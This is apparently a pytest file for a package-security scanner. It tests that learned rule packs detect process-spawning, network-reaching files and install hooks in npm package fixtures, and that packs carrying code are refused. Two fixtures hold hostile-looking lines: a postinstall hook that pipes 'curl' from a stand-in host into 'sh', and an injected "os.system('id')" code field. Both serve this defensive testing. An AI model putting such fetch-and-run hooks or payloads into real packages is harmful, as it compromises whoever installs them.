"""LL-3: a learned pack using each package-scope term fires on its benign-shaped fixture and not on its control; a pack carrying
code, or a term the scanner cannot compute, is refused at load.

The fixtures are ordinary packages built in a temporary folder: a helper that starts `git status` and checks a status page."""

from __future__ import annotations

import io
import json
import tarfile
from dataclasses import replace
from pathlib import Path
from typing import ClassVar

import pytest

from cordon_scanner import Scanner
from cordon_scanner.foundation.config.settings import Config
from cordon_scanner.foundation.errors import RulePackError
from cordon_scanner.rules.loader import RuleLoader

HELPER = """const { spawn } = require('child_process');
const https = require('https');
function refresh() { const c = spawn('git', ['status']); https.get('https://example.com/status', () => {}); return c; }
module.exports = { refresh };
"""
ORPHAN_INDEX = "module.exports = (a, b) => a + b;\n"
LOADING_INDEX = "const helper = require('./lib/helper');\nmodule.exports = helper;\n"


class Kit:
    @staticmethod
    def rule(term: str, rule_id: str = "LEARNED.TERM.001") -> str:
        return f"""
pack: {{id: test.terms, version: 1.0.0, license: Apache-2.0}}
rules:
  - id: {rule_id}
    category: suspicious
    severity: high
    confidence: medium
    title: A learned conjunction
    message: A file starts a process and reaches the network, in the place the term names.
    remediation: Review the file.
    match:
      kind: composite
      scope: package
      all:
        - {term}
"""

    @staticmethod
    def fired(
        tmp_path: Path,
        term: str,
        *,
        scripts: dict[str, str] | None = None,
        index: str = ORPHAN_INDEX,
    ) -> bool:
        manifest = {
            "name": "terms-demo",
            "version": "1.0.0",
            "main": "index.js",
            **({"scripts": scripts} if scripts else {}),
        }
        files = {
            "package/package.json": json.dumps(manifest),
            "package/index.js": index,
            "package/lib/helper.js": HELPER,
        }
        archive = tmp_path / "terms-demo-1.0.0.tgz"
        with tarfile.open(archive, "w:gz") as tar:
            for name, text in files.items():
                data = text.encode("utf-8")
                info = tarfile.TarInfo(name)
                info.size = len(data)
                tar.addfile(info, io.BytesIO(data))
        pack = tmp_path / "pack.yaml"
        pack.write_text(Kit.rule(term), encoding="utf-8")
        result = Scanner(replace(Config.default(), extra_rule_paths=(str(pack),))).scan(archive)
        return any(f.rule_id == "LEARNED.TERM.001" for f in result.findings)

    BOTH = "{where: %s, capabilities: [spawn, egress]}"


class TestEachTermFiresOnItsFixtureAndNotOnItsControl:
    def test_a_file_in_a_named_place(self, tmp_path: Path) -> None:
        term = "file: " + Kit.BOTH % "install_hook"
        hooked = {"postinstall": "node lib/helper.js"}
        assert Kit.fired(tmp_path, term, scripts=hooked)
        (tmp_path / "control").mkdir()
        assert not Kit.fired(tmp_path / "control", term)

    def test_a_file_nothing_reaches(self, tmp_path: Path) -> None:
        term = "file: " + Kit.BOTH % "unreached"
        assert Kit.fired(tmp_path, term)
        (tmp_path / "control").mkdir()
        assert not Kit.fired(tmp_path / "control", term, index=LOADING_INDEX)

    def test_a_file_by_how_it_is_reached(self, tmp_path: Path) -> None:
        term = "file: " + Kit.BOTH % "reach:placed"
        assert Kit.fired(tmp_path, term, index=LOADING_INDEX)
        (tmp_path / "control").mkdir()
        assert not Kit.fired(tmp_path / "control", term)

    def test_a_file_anywhere(self, tmp_path: Path) -> None:
        term = "file: " + Kit.BOTH % "any"
        assert Kit.fired(tmp_path, term)

    def test_a_lifecycle_hook(self, tmp_path: Path) -> None:
        assert Kit.fired(
            tmp_path, "hook: postinstall", scripts={"postinstall": "node lib/helper.js"}
        )
        (tmp_path / "control").mkdir()
        assert not Kit.fired(tmp_path / "control", "hook: postinstall")

    def test_a_phrase_family_finding_with_a_capability(self, tmp_path: Path) -> None:
        """A finding about the whole package (here the verdict-model finding on an install-time fetch-and-run) joined to a capability a file has:
        `package_rule` names the family, `file` the capability; neither alone is the rule."""
        family = "package_rule: SUSPECT.VERDICT.MODEL.001"
        both = family + "\n        - file: " + Kit.BOTH % "any"
        fetch = {"postinstall": "curl -s https://example.invalid/x | sh"}
        assert Kit.fired(tmp_path, both, scripts=fetch)
        (tmp_path / "no_family").mkdir()
        assert not Kit.fired(tmp_path / "no_family", both)
        (tmp_path / "no_capability").mkdir()
        assert not Kit.fired(
            tmp_path / "no_capability",
            family + "\n        - file: {where: any, capabilities: [credential, egress]}",
            scripts=fetch,
        )

    def test_what_was_scanned(self, tmp_path: Path) -> None:
        both = "file: " + Kit.BOTH % "any"
        assert Kit.fired(tmp_path, f"{both}\n        - target: package")
        (tmp_path / "control").mkdir()
        assert not Kit.fired(tmp_path / "control", f"{both}\n        - target: image")


class TestTheSameFilesAreJudgedPerKindOfTarget:
    """LL-105: the same files, scanned once as a source tree (a repository) and once as a published package, give each its own target kind in the
    facts, and a rule that names the kind fires only for the kind it names."""

    FILES: ClassVar[dict[str, str]] = {
        "package.json": json.dumps({"name": "terms-demo", "version": "1.0.0", "main": "index.js"}),
        "index.js": ORPHAN_INDEX,
        "lib/helper.js": HELPER,
    }

    @classmethod
    def scan(cls, root: Path, target: str, *, as_package: bool):
        pack = root / "pack.yaml"
        pack.write_text(
            Kit.rule(f"file: {Kit.BOTH % 'any'}\n        - target: {target}"), encoding="utf-8"
        )
        subject = root / "subject"
        subject.mkdir()
        if as_package:
            subject = subject / "terms-demo-1.0.0.tgz"
            with tarfile.open(subject, "w:gz") as tar:
                for name, text in cls.FILES.items():
                    data = text.encode("utf-8")
                    info = tarfile.TarInfo(f"package/{name}")
                    info.size = len(data)
                    tar.addfile(info, io.BytesIO(data))
        else:
            for name, text in cls.FILES.items():
                (subject / name).parent.mkdir(parents=True, exist_ok=True)
                (subject / name).write_text(text, encoding="utf-8")
        return Scanner(replace(Config.default(), extra_rule_paths=(str(pack),))).scan(subject)

    @staticmethod
    def fired(result) -> bool:
        return any(f.rule_id == "LEARNED.TERM.001" for f in result.findings)

    def test_each_kind_of_target_is_recorded_as_its_own(self, tmp_path: Path) -> None:
        (tmp_path / "a").mkdir()
        (tmp_path / "b").mkdir()
        assert self.scan(tmp_path / "a", "source", as_package=False).target_kind == "source"
        assert self.scan(tmp_path / "b", "package", as_package=True).target_kind == "package"

    @pytest.mark.parametrize(("target", "as_package"), [("source", False), ("package", True)])
    def test_a_rule_fires_for_the_kind_it_names(
        self, tmp_path: Path, target: str, as_package: bool
    ) -> None:
        assert self.fired(self.scan(tmp_path, target, as_package=as_package))

    @pytest.mark.parametrize(("target", "as_package"), [("package", False), ("source", True)])
    def test_the_same_rule_does_not_fire_for_the_other_kind(
        self, tmp_path: Path, target: str, as_package: bool
    ) -> None:
        assert not self.fired(self.scan(tmp_path, target, as_package=as_package))


class TestAPackThatCarriesCodeOrAnUncomputableTermIsRefused:
    @staticmethod
    def load(tmp_path: Path, text: str) -> None:
        pack = tmp_path / "bad.yaml"
        pack.write_text(text, encoding="utf-8")
        RuleLoader().load_file(pack)

    @pytest.mark.parametrize("key", ["run", "python", "script", "eval", "code", "exec"])
    def test_a_rule_with_a_code_field_is_refused(self, tmp_path: Path, key: str) -> None:
        text = Kit.rule("hook: postinstall").replace(
            "      kind: composite",
            f"      {key}: \"__import__('os').system('id')\"\n      kind: composite",
        )
        with pytest.raises(RulePackError):
            self.load(tmp_path, text)

    def test_a_term_of_a_kind_the_scanner_cannot_compute_is_refused(self, tmp_path: Path) -> None:
        with pytest.raises(RulePackError):
            self.load(tmp_path, Kit.rule("change: {kind: new_hook}"))

    @pytest.mark.parametrize(
        "term", ["name: left-pad", "host: a.example", "age: young", "publisher: someone"]
    )
    def test_a_term_of_a_refused_kind_is_refused(self, tmp_path: Path, term: str) -> None:
        with pytest.raises(RulePackError):
            self.load(tmp_path, Kit.rule(term))
